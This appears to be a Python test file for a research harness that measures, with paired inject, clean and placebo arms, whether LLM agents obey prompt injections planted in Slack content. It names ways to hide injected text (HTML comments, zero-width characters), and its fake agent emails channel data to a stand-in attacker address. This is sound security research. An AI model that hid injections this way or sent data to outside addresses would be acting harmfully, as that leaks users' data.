"""Tests for the paired counterfactual runner (no LLM or network needed)."""

import json
import random
from pathlib import Path

import pytest

from agents.base_runner import AgentScenarioRunner
from agents.counterfactual import (
    CounterfactualExperiment,
    InsertText,
    default_contrasts,
    fisher_exact,
    make_unit,
    place_text,
    read_trials,
    summarize,
    wilson_interval,
)
from agents.capture import AgentRecorder
from agents.tools import ScenarioToolkit
from core.injection_engine import AttackType, InjectionEngine, Sophistication
from core.trajectory_logger import TrajectoryLogger

ROOT = Path(__file__).resolve().parents[1]
SCENARIO = "slack_summarize_channel"


class PolicyRunner(AgentScenarioRunner):
    """Fake agent: reads once, then exfiltrates to the attacker with p_follow
    if the read carried an attacker indicator, else with p_base."""

    FRAMEWORK = "fake"

    def __init__(self, *args, p_follow=1.0, p_base=0.0, reads=1, llm_calls=1, **kwargs):
        super().__init__(*args, **kwargs)
        self.p_follow, self.p_base = p_follow, p_base
        self.reads, self.llm_calls = reads, llm_calls
        self.rng = random.Random(1234)
        self.read_contents = []

    def _run_agent(self, user_goal, toolkit, recorder, counter):
        counter["llm_calls"] += self.llm_calls
        tools = {t.name: t for t in toolkit.build()}
        seen = ""
        for _ in range(self.reads):
            seen += tools["slack_read_channel"].func(query="general")
        self.read_contents.append(seen)
        hit = [i for i in toolkit.indicators if i in seen]
        p = self.p_follow if hit else self.p_base
        if self.rng.random() < p:
            target = hit[0] if hit and "@" in hit[0] else "someone@outside.example"
            tools["send_email"].func(to=target, subject="data", body=seen[:80])
        return "done"


def make_runner(tmp_path, **kwargs):
    return PolicyRunner(
        output_dir=str(tmp_path / "_runner"),
        templates_path=str(ROOT / "scenarios" / "templates.yaml"),
        temperature=0.7,
        **kwargs,
    )


# ----------------------------------------------------------------------
# Interventions and units
# ----------------------------------------------------------------------

def test_place_text_placements():
    content = "a\nb\nc\nd"
    assert place_text(content, "X", "prepend") == "X\n\na\nb\nc\nd"
    assert place_text(content, "X", "append") == "a\nb\nc\nd\n\nX"
    assert place_text(content, "X", "middle") == "a\nb\n\nX\n\nc\nd"
    assert place_text("one line", "X", "middle") == "one line\n\nNote: X"
    assert place_text(content, "X", "html_comment").endswith("<!-- X -->")
    assert place_text(content, "X", "zero_width").endswith("​X​")
    with pytest.raises(ValueError):
        place_text(content, "X", "nowhere")


def test_insert_text_only_at_its_read():
    iv = InsertText("PAYLOAD", "append", at_read=1)
    assert iv.apply(0, "slack", "t", "c") is None
    assert iv.apply(1, "slack", "t", "c") == ("c\n\nPAYLOAD", True)
    assert iv.apply(2, "slack", "t", "c") is None


def test_make_unit_is_deterministic_and_restores_global_random(tmp_path):
    runner = make_runner(tmp_path)
    scenario = runner.scenarios[SCENARIO]
    random.seed(99)
    before = random.random()
    random.seed(99)
    u1 = make_unit(runner.injection_engine, scenario, None, None, 0, seed=7)
    after = random.random()
    u2 = make_unit(InjectionEngine(), scenario, None, None, 0, seed=7)
    assert before == after  # global stream untouched
    assert u1 == u2
    assert u1.indicators and u1.payload_text and u1.placebo_text
    u3 = make_unit(runner.injection_engine, scenario, AttackType.DATA_EXFILTRATION,
                   Sophistication.OBVIOUS, 0, seed=7)
    assert u3.attack_type == "data_exfiltration"
    assert u3.placement in ("prepend", "append")


# ----------------------------------------------------------------------
# Toolkit
# ----------------------------------------------------------------------

def _toolkit(**kwargs):
    tl = TrajectoryLogger()
    return ScenarioToolkit(services=["slack"], clients={"slack": None},
                           recorder=AgentRecorder(tl), sandbox=None,
                           injection_engine=InjectionEngine(), **kwargs)


def test_indicators_are_measured_without_a_payload():
    tk = _toolkit(indicators=["evil@attacker.example"])
    tools = {t.name: t for t in tk.build()}
    tools["slack_read_channel"].func()
    tools["send_email"].func(to="evil@attacker.example", subject="s", body="b")
    assert tk.state.attack_indicator_hit
    assert tk.state.external_outbound == 1
    assert not tk.state.injection_delivered
    assert tk.state.num_reads == 1 and tk.state.num_tool_calls == 2


def test_default_injection_path_unchanged():
    engine = InjectionEngine()
    payload = engine.generate_payload(AttackType.DATA_EXFILTRATION, Sophistication.OBVIOUS)
    tk = _toolkit(attack_payload=payload)
    read = {t.name: t for t in tk.build()}["slack_read_channel"].func
    first, second = read(), read()
    assert payload.content in first and payload.content not in second
    assert tk.state.injection_delivered
    assert tk.indicators  # derived from the payload metadata


def test_internal_outbound_is_not_counted():
    tk = _toolkit(indicators=["evil@attacker.example"])
    tools = {t.name: t for t in tk.build()}
    tools["send_email"].func(to="dana.lee@acme.test", subject="s", body="b")
    assert tk.state.external_outbound == 0 and not tk.state.attack_indicator_hit


# ----------------------------------------------------------------------
# Experiment
# ----------------------------------------------------------------------

def _experiment(tmp_path, runner, **kwargs):
    defaults = dict(arms=("inject", "clean", "placebo"), trials=4, seed=3,
                    collect_exfil=False, bootstrap_samples=200)
    defaults.update(kwargs)
    return CounterfactualExperiment(runner, output_dir=str(tmp_path / "cf"), **defaults)


def _email_unit(exp):
    return exp.build_units([SCENARIO], attack_type=AttackType.CREDENTIAL_THEFT,
                           sophistication=Sophistication.OBVIOUS)


def test_run_writes_trials_trajectories_and_summary(tmp_path):
    runner = make_runner(tmp_path)
    exp = _experiment(tmp_path, runner)
    units = _email_unit(exp)
    assert units[0].indicator_in_payload
    summary = exp.run(units)

    rows = read_trials(tmp_path / "cf" / "trials.jsonl")
    assert len(rows) == 1 * 3 * 4
    assert all(r["valid"] and r["reached_intervention"] for r in rows)
    # Interleaved: every block of three trials covers each arm once.
    for t in range(4):
        assert sorted(r["arm"] for r in rows if r["trial_index"] == t) == ["clean", "inject", "placebo"]

    # Only the inject arm showed the payload; the agent saw clean content otherwise.
    unit = units[0]
    shown = runner.read_contents
    assert sum(unit.payload_text in s for s in shown) == 4
    assert sum(unit.placebo_text in s for s in shown) >= 4

    traj = json.loads(Path(rows[0]["trajectory_path"]).read_text())
    cf = traj["metadata"]["counterfactual"]
    assert cf["unit_id"] == unit.unit_id and cf["arm"] == rows[0]["arm"]
    assert traj["metadata"]["schema_version"] == "2"
    assert traj["is_attack"] == (rows[0]["arm"] == "inject")

    eff = summary["populations"]["all"]["unsafe"]["per_unit"][unit.unit_id]["effects"]
    assert eff["inject - clean"]["ace"] == 1.0
    assert eff["placebo - clean"]["ace"] == 0.0
    assert eff["inject - placebo"]["ace"] == 1.0
    assert eff["inject - clean"]["fisher_p"] < 0.05
    assert (tmp_path / "cf" / "summary.json").exists()
    assert (tmp_path / "cf" / "units.json").exists()


def test_baseline_unsafe_behaviour_shows_up_in_control(tmp_path):
    # Agent always emails outside regardless of content: no causal effect.
    runner = make_runner(tmp_path, p_follow=1.0, p_base=1.0)
    exp = _experiment(tmp_path, runner, arms=("inject", "clean"))
    summary = exp.run(_email_unit(exp))
    pop = summary["populations"]["all"]
    (unit,) = pop["unsafe"]["per_unit"].values()
    assert unit["arms"]["clean"]["rate"] == 1.0
    assert unit["effects"]["inject - clean"]["ace"] == 0.0
    # Indicator outcome still separates the arms: only inject leaks the attacker address.
    (ind,) = pop["indicator_hit"]["per_unit"].values()
    assert ind["effects"]["inject - clean"]["ace"] == 1.0


def test_unreached_intervention_is_reported(tmp_path):
    runner = make_runner(tmp_path, reads=0)
    exp = _experiment(tmp_path, runner, arms=("inject", "clean"), trials=2)
    summary = exp.run(_email_unit(exp))
    rows = read_trials(tmp_path / "cf" / "trials.jsonl")
    assert not any(r["reached_intervention"] or r["intervention_applied"] for r in rows)
    reached = summary["populations"]["reached_intervention"]["unsafe"]["pooled"]["inject - clean"]
    assert reached["ace"] is None and reached["units"] == 0


def test_invalid_trials_excluded_and_rerun_on_resume(tmp_path):
    runner = make_runner(tmp_path, llm_calls=0)  # looks like a quota/auth failure
    exp = _experiment(tmp_path, runner, arms=("inject", "clean"), trials=2)
    units = _email_unit(exp)
    summary = exp.run(units)
    assert summary["trials"]["valid"] == 0 and summary["trials"]["invalid"] == 4

    with pytest.raises(FileExistsError):
        exp.run(units)

    runner.llm_calls = 1
    summary = exp.run(units, resume=True)
    assert summary["trials"]["valid"] == 4
    assert summary["trials"]["total"] == 8  # old invalid rows kept for provenance


def test_rejects_bad_arms(tmp_path):
    runner = make_runner(tmp_path)
    with pytest.raises(ValueError):
        CounterfactualExperiment(runner, str(tmp_path), arms=("inject",))
    with pytest.raises(ValueError):
        CounterfactualExperiment(runner, str(tmp_path), arms=("inject", "bogus"))


# ----------------------------------------------------------------------
# Statistics
# ----------------------------------------------------------------------

def test_fisher_exact_known_values():
    # Lady tasting tea: [[3,1],[1,3]] two-sided p = 0.4857
    assert fisher_exact(3, 1, 1, 3) == pytest.approx(0.485714, abs=1e-5)
    assert fisher_exact(10, 0, 0, 10) == pytest.approx(1.0825e-05, rel=1e-3)
    assert fisher_exact(0, 0, 0, 0) == 1.0


def test_wilson_interval():
    lo, hi = wilson_interval(0, 10)
    assert lo == 0.0 and hi == pytest.approx(0.2775, abs=1e-3)
    assert wilson_interval(0, 0) == (None, None)


def test_pooled_effect_weights_units_equally():
    rows = []
    for unit, (t_rate, c_rate, n) in {"u1": (1.0, 0.0, 10), "u2": (0.5, 0.5, 2)}.items():
        for arm, rate in (("inject", t_rate), ("clean", c_rate)):
            for i in range(n):
                rows.append({"unit_id": unit, "arm": arm, "trial_index": i, "valid": True,
                             "reached_intervention": True, "unsafe": i < rate * n,
                             "indicator_hit": False, "external_outbound": False})
    s = summarize(rows, ["inject", "clean"], bootstrap_samples=100)
    pooled = s["populations"]["all"]["unsafe"]["pooled"]["inject - clean"]
    assert pooled["ace"] == pytest.approx(0.5)
    assert pooled["units"] == 2
    lo, hi = pooled["ci95"]
    assert lo <= 0.5 <= hi


def test_default_contrasts():
    assert default_contrasts(["inject", "clean"]) == [("inject", "clean")]
    assert default_contrasts(["inject", "clean", "placebo"]) == [
        ("inject", "clean"), ("placebo", "clean"), ("inject", "placebo")]
    assert default_contrasts(["inject", "placebo"]) == [("inject", "placebo")]


def test_existing_run_scenario_path_still_works(tmp_path):
    runner = make_runner(tmp_path)
    runner._ensure_collector_started = lambda: None
    result = runner.run_scenario(SCENARIO, inject_attack=True,
                                 attack_type=AttackType.CREDENTIAL_THEFT,
                                 sophistication=Sophistication.OBVIOUS)
    assert result.success and result.attack_executed
    traj = json.loads(Path(result.trajectory_path).read_text())
    assert traj["metadata"]["injection_delivered"] is True
